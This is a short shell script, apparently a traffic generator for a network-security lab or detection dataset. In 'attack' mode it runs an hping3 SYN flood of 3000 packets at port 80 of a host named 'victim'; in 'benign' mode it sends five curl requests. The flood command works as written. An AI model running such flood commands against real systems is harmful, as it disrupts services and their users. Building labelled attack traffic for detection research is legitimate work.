#!/bin/sh
# MODE=attack: hping3 SYN flood to victim:80, 1 packet per 1000 us, 3000 packets. MODE=benign: 5 HTTP GETs.
sleep 2
case "$MODE" in
  attack) hping3 -S -p 80 -i u1000 -c 3000 victim; echo "hping3 exit $?"; exit 0 ;;
  benign) for i in 1 2 3 4 5; do curl -s -o /dev/null -w "GET $i %{http_code}\n" http://victim/; sleep 0.5; done ;;
  *) echo "Error: mode '$MODE' is not attack or benign." >&2; exit 2 ;;
esac

